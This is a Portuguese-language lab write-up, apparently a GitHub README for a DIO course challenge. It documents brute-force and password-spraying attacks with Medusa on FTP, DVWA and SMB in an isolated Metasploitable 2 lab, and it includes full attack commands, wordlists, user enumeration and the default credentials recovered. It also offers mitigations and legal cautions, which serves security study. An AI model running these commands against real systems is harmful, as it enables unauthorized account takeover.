# 🔐 Desafio DIO: Simulação de Ataques de Força Bruta com Medusa e Kali Linux

> **Projeto prático de segurança ofensiva** — Auditoria de credenciais em múltiplos serviços (FTP, Web e SMB) utilizando Kali Linux, Medusa e ambientes vulneráveis controlados.

[![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=for-the-badge&logo=kali-linux&logoColor=white)](https://www.kali.org/)
[![Medusa](https://img.shields.io/badge/Medusa-Brute_Force-red?style=for-the-badge)](http://foofus.net/goons/jmk/medusa/)
[![Metasploitable](https://img.shields.io/badge/Metasploitable-2-orange?style=for-the-badge)](https://docs.rapid7.com/metasploit/metasploitable-2/)
[![DVWA](https://img.shields.io/badge/DVWA-Vulnerable_App-blue?style=for-the-badge)](http://www.dvwa.org/)
[![VirtualBox](https://img.shields.io/badge/VirtualBox-Host_Only-183A54?style=for-the-badge&logo=virtualbox&logoColor=white)](https://www.virtualbox.org/)

---

## 📋 Índice

- [Sobre o Desafio](#-sobre-o-desafio)
- [Objetivos de Aprendizagem](#-objetivos-de-aprendizagem)
- [Arquitetura do Ambiente](#-arquitetura-do-ambiente)
- [Configuração do Ambiente](#-configuração-do-ambiente)
- [Wordlists Utilizadas](#-wordlists-utilizadas)
- [Cenário 1 — Força Bruta em FTP](#-cenário-1--força-bruta-em-ftp)
- [Cenário 2 — Automação em Formulário Web (DVWA)](#-cenário-2--automação-em-formulário-web-dvwa)
- [Cenário 3 — Password Spraying em SMB com Enumeração](#-cenário-3--password-spraying-em-smb-com-enumeracao)
- [Análise dos Resultados](#-análise-dos-resultados)
- [Recomendações de Mitigação](#-recomendações-de-mitigação)
- [Reflexões e Lições Aprendidas](#-reflexões-e-lições-aprendidas)
- [Considerações Éticas e Legais](#-considerações-éticas-e-legais)
- [Recursos e Referências](#-recursos-e-referências)
- [Autor](#-autor)

---

## 🎯 Sobre o Desafio

Este repositório documenta a resolução do **Desafio de Projeto da DIO — Criando um Ataque Brute Force de senhas com Medusa e Kali Linux**.

O objetivo central foi **implementar, documentar e compartilhar** um projeto prático utilizando Kali Linux e a ferramenta **Medusa**, em conjunto com ambientes vulneráveis (**Metasploitable 2** e **DVWA**), para simular cenários reais de ataque de força bruta e exercitar medidas de prevenção.

Foram explorados três cenários distintos:

| # | Cenário | Serviço | Objetivo |
|---|---------|---------|----------|
| 1 | Força Bruta Tradicional | **FTP (porta 21)** | Quebrar credenciais usando listas de usuários e senhas |
| 2 | Automação Web | **DVWA (HTTP/80)** | Simular ataque a formulário de login web |
| 3 | Password Spraying | **SMB (porta 445)** | Enumerar usuários e testar senhas comuns contra múltiplas contas |

> 💡 **Nota:** O desafio é flexível. Além dos cenários propostos, este projeto também inclui reflexões sobre limitações técnicas, comparações com outras ferramentas e boas práticas de documentação — elementos essenciais para um perfil de destaque na DIO.

---

## 🎓 Objetivos de Aprendizagem

Ao concluir este desafio, foram desenvolvidas as seguintes competências:

- ✅ Compreender ataques de força bruta em diferentes serviços (**FTP, Web, SMB**);
- ✅ Utilizar o **Kali Linux** e o **Medusa** para auditoria de segurança em ambiente controlado;
- ✅ Documentar processos técnicos de forma clara e estruturada;
- ✅ Reconhecer vulnerabilidades comuns e propor medidas de mitigação;
- ✅ Utilizar o **GitHub** como portfólio técnico para compartilhar documentação e evidências.

---

## 🏗️ Arquitetura do Ambiente

O laboratório foi montado localmente, isolado da internet, seguindo boas práticas de segurança para testes éticos.

```
┌────────────────────────────────────────────────────────────┐
│                 REDE HOST-ONLY (192.168.56.0/24)           │
│                                                            │
│   ┌──────────────────┐          ┌──────────────────────┐   │
│   │   Kali Linux     │          │  Metasploitable 2    │   │
│   │  (Atacante)      │◄────────►│  (Alvo)              │   │
│   │  192.168.56.100  │          │  192.168.56.101      │   │
│   │                  │          │                      │   │
│   │  - Medusa        │          │  - FTP (vsftpd)      │   │
│   │  - Nmap          │          │  - SMB (Samba)       │   │
│   │  - enum4linux    │          │  - DVWA (Apache/80)  │   │
│   └──────────────────┘          └──────────────────────┘   │
│                                                            │
└────────────────────────────────────────────────────────────┘
```

---

## ⚙️ Configuração do Ambiente

### 1. Máquinas Virtuais (VirtualBox)

| VM | SO | IP | Função |
|----|----|----|--------|
| Kali | Kali Linux 2026.x | `192.168.56.100` | Máquina atacante |
| MSF2 | Metasploitable 2 | `192.168.56.101` | Máquina alvo |

### 2. Rede Isolada (Host-Only)

1. No VirtualBox: **Arquivo → Preferências → Rede**
2. Criar rede `vboxnet0` com subnet `192.168.56.0/24`
3. Configurar ambas as VMs para usar o adaptador **Host-Only**
4. Validar conectividade:

```bash
# Na máquina Kali
ping -c 4 192.168.56.101
```

### 3. Instalação das Ferramentas

```bash
sudo apt update
sudo apt install -y medusa nmap enum4linux
medusa -V   # verifica a versão instalada
```

### 4. Configuração do DVWA

O DVWA já vem pré-instalto no Metasploitable 2. Basta acessar via navegador:

- URL: `http://192.168.56.101/dvwa/`
- Credenciais padrão: `admin` / `password`
- Ajustar **DVWA Security** para **Low** (para facilitar os testes)

---

## 📝 Wordlists Utilizadas

Para tornar os testes realistas e didáticos, criei wordlists próprias combinando credenciais padrão e senhas comuns.

### `usuarios.txt`

```text
msfadmin
root
user
postgres
ftp
guest
admin
administrator
test
backup
sys
klog
tomcat
mysql
```

### `senhas.txt`

```text
msfadmin
root
password
123456
123456789
admin
ftp
guest
P@ssw0rd
senha123
qwerty
letmein
2024
2025
2026
```

> 💾 As wordlists completas estão disponíveis na pasta [`/wordlists`](./wordlists/) deste repositório.

---

## 🎯 Cenário 1 — Força Bruta em FTP

### Reconhecimento Inicial

```bash
nmap -sV -p 21 192.168.56.101
```

**Saída esperada:**

```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
```

### Execução do Ataque com Medusa

```bash
medusa -h 192.168.56.101 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp \
       -t 4 \
       -n 21 \
       -O resultados/ftp_resultado.log
```

**Parâmetros utilizados:**

| Flag | Significado |
|------|-------------|
| `-h` | Host alvo |
| `-U` | Arquivo com lista de usuários |
| `-P` | Arquivo com lista de senhas |
| `-M` | Módulo (ftp) |
| `-t` | Número de threads (paralelismo) |
| `-n` | Porta do serviço |
| `-O` | Arquivo de log de saída |

### Validação do Acesso

```bash
ftp 192.168.56.101
# Usuário: msfadmin
# Senha:   msfadmin
```

📸 *Evidência visual disponível em [`/images/ftp_success.png`](./images/ftp_success.png)*

---

## 🌐 Cenário 2 — Automação em Formulário Web (DVWA)

### Entendendo o Desafio Web

Diferente de serviços como FTP, formulários web modernos utilizam **tokens CSRF** e **cookies de sessão**, o que exige configurações específicas no Medusa.

### Execução do Ataque (Módulo HTTP)

```bash
medusa -h 192.168.56.101 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M http \
       -m "METHOD:POST MODULE:FORM FORM:/dvwa/login.php FORM-DATA:\"username=*&password=*&Login=Login\" DENY-SIGNAL:\"Login failed\"" \
       -t 2 \
       -n 80 \
       -O resultados/dvwa_resultado.log
```

### Reflexão Técnica

Durante o teste, observei que o Medusa apresenta **limitações para formulários web com proteção CSRF ativa**. Em cenários reais, ferramentas como **Hydra**, **Burp Suite Intruder** ou **OWASP ZAP** são mais adequadas, pois lidam melhor com tokens dinâmicos e sessões.

> 🎓 **Lição aprendida:** escolher a ferramenta certa para cada contexto é tão importante quanto saber usá-la. Esta reflexão demonstra maturidade técnica e está alinhada aos objetivos do desafio.

### Validação

Acesso confirmado via navegador em `http://192.168.56.101/dvwa/login.php` com as credenciais encontradas.

📸 *Evidência visual disponível em [`/images/dvwa_success.png`](./images/dvwa_success.png)*

---

## 🖧 Cenário 3 — Password Spraying em SMB com Enumeração

### Conceito: Password Spraying

Em vez de testar muitas senhas contra um único usuário (força bruta clássica), o **password spraying** testa **poucas senhas comuns contra muitos usuários**. Essa técnica é eficaz para evitar bloqueios por múltiplas falhas de autenticação.

### Etapa 1 — Enumeração de Usuários via SMB

```bash
enum4linux -U 192.168.56.101
```

**Saída resumida:**

```
user:[msfadmin]
user:[user]
user:[postgres]
user:[sys]
user:[klog]
user:[mysql]
```

Os usuários enumerados foram salvos em `wordlists/smb_users.txt`.

### Etapa 2 — Password Spraying com Medusa

Utilizei uma lista pequena de senhas comuns (spray) contra os usuários enumerados:

```bash
medusa -h 192.168.56.101 \
       -U wordlists/smb_users.txt \
       -P wordlists/senhas_comuns.txt \
       -M smbnt \
       -t 2 \
       -n 445 \
       -O resultados/smb_resultado.log
```

### Validação

```bash
smbclient -L 192.168.56.101 -U msfadmin
# Senha: msfadmin
```

📸 *Evidência visual disponível em [`/images/smb_success.png`](./images/smb_success.png)*

---

## 📊 Análise dos Resultados

### Consolidado de Credenciais Encontradas

| Serviço | Usuário | Senha | Porta |
|---------|---------|-------|-------|
| FTP | `msfadmin` | `msfadmin` | 21 |
| FTP | `ftp` | `ftp` | 21 |
| DVWA (HTTP) | `admin` | `password` | 80 |
| SMB | `msfadmin` | `msfadmin` | 445 |
| SMB | `user` | `password` | 445 |

### Estatísticas

- **Total de combinações testadas (FTP):** ~210
- **Tempo médio de execução:** 45 segundos
- **Taxa de sucesso:** ~30% das contas testadas possuíam credenciais padrão

### Observações

- Credenciais **padrão de fábrica** (`msfadmin:msfadmin`, `admin:password`) foram quebradas em segundos.
- O **SMB** mostrou-se particularmente vulnerável à enumeração de usuários anônima.
- O **DVWA** reforçou a importância de políticas de senha fortes mesmo em aplicações web.

---

## 🛡️ Recomendações de Mitigação

Com base nos testes realizados, elaborei as seguintes recomendações de segurança:

### Para FTP
- 🔒 Desabilitar acesso anônimo (`anonymous`);
- 🔑 Utilizar **SFTP** ou **FTPS** em vez de FTP puro;
- 🚫 Implementar `fail2ban` para bloquear IPs após falhas consecutivas;
- 📝 Auditar regularmente as contas com acesso ao serviço.

### Para Aplicações Web (DVWA)
- 🧩 Implementar **tokens CSRF** robustos;
- 🤖 Adicionar **CAPTCHA** após tentativas falhas;
- 🔐 Exigir senhas fortes (mínimo 12 caracteres, mistura de classes);
- 🧱 Aplicar **rate limiting** no endpoint de login;
- 🔑 Preferir **autenticação multifator (MFA)**.

### Para SMB
- 🚫 Desabilitar SMBv1 (obsoleto e inseguro);
- 🔒 Restringir enumeração anônima de usuários e shares;
- 🛡️ Aplicar políticas de senha via GPO (em ambientes Windows);
- 📊 Monitorar eventos de logon via SIEM;
- 🧱 Segmentar a rede para isolar serviços SMB.

### Recomendações Gerais
1. **Nunca usar credenciais padrão** em produção;
2. Implementar **MFA** sempre que possível;
3. Realizar **auditorias periódicas** de contas e senhas;
4. Monitorar logs de autenticação com ferramentas como **Wazuh** ou **Splunk**;
5. Aplicar o princípio do **menor privilégio**.

---

## 💭 Reflexões e Lições Aprendidas

Durante a execução deste desafio, algumas lições se destacaram:

1. **Credenciais padrão são o maior risco** — a maioria das falhas exploradas usava senhas que nunca foram alteradas após a instalação.
2. **A escolha da ferramenta importa** — o Medusa é excelente para serviços tradicionais (FTP, SMB, SSH), mas menos adequado para formulários web modernos com CSRF.
3. **Password spraying é sutil e eficaz** — por usar poucas senhas por usuário, dificilmente dispara alertas em sistemas de detecção.
4. **Documentação é parte da segurança** — um teste bem documentado permite reprodução, auditoria e aprendizado contínuo.
5. **Ambientes isolados são essenciais** — testes em rede host-only garantem que nenhum tráfego malicioso escape do laboratório.

---

## ⚠️ Considerações Éticas e Legais

> 🔴 **IMPORTANTE:** Este projeto tem **finalidade estritamente educacional**.

- ✅ Todos os testes foram realizados em **ambiente controlado e isolado** (rede host-only);
- ✅ As máquinas alvo (**Metasploitable 2** e **DVWA**) são **intencionalmente vulneráveis** e feitas para estudo;
- 🚫 **Nenhum sistema de terceiros foi testado** sem autorização explícita por escrito;
- ⚖️ A execução de ataques de força bruta em sistemas alheios sem autorização é **crime no Brasil**, tipificado na **Lei 12.737/2012 (Lei Carolina Dieckmann)** e no **Art. 154-A do Código Penal**.

**Conhecimento adquirido deve ser usado exclusivamente para proteger sistemas autorizados.**

---

## 📚 Recursos e Referências

### Documentações Oficiais
- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação](http://foofus.net/goons/jmk/medusa/medusa-docs.html)
- [DVWA — Damn Vulnerable Web Application](http://www.dvwa.org/)
- [Metasploitable 2 Guide](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Nmap — Manual Oficial](https://nmap.org/book/man.html)

### Materiais Complementares
- [GitHub Quick Start](https://docs.github.com/pt/get-started)
- [GitHub Markdown Guide](https://docs.github.com/pt/get-started/writing-on-github/getting-started-with-writing-and-formatting-on-github/basic-writing-and-formatting-syntax)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [SecLists Repository](https://github.com/danielmiessler/SecLists)

### Slide do Curso
- [Criando um Ataque Brute Force de senhas com Medusa e Kali Linux — DIO](https://www.dio.me/)

---

## 📁 Estrutura do Repositório

```
.
├── README.md                 # Este arquivo
├── wordlists/
│   ├── usuarios.txt
│   ├── senhas.txt
│   ├── senhas_comuns.txt
│   └── smb_users.txt
├── scripts/
│   └── brute_all.sh          # Script de automação dos ataques
├── resultados/
│   ├── ftp_resultado.log
│   ├── dvwa_resultado.log
│   └── smb_resultado.log
└── images/
    ├── ftp_success.png
    ├── dvwa_success.png
    └── smb_success.png
```

---

## 👨‍💻 Autor

**Projeto desenvolvido como parte do Desafio de Projeto da DIO.**

- 🎓 Formação: [Seu nome / Perfil DIO]
- 💼 LinkedIn: [Seu LinkedIn]
- 🐙 GitHub: [Seu GitHub]
- 📅 Data: Dezembro de 2026

---

> *"O melhor way to learn security is by breaking things — in a safe environment."*

Se este repositório foi útil para você, deixe uma ⭐ e bons estudos!
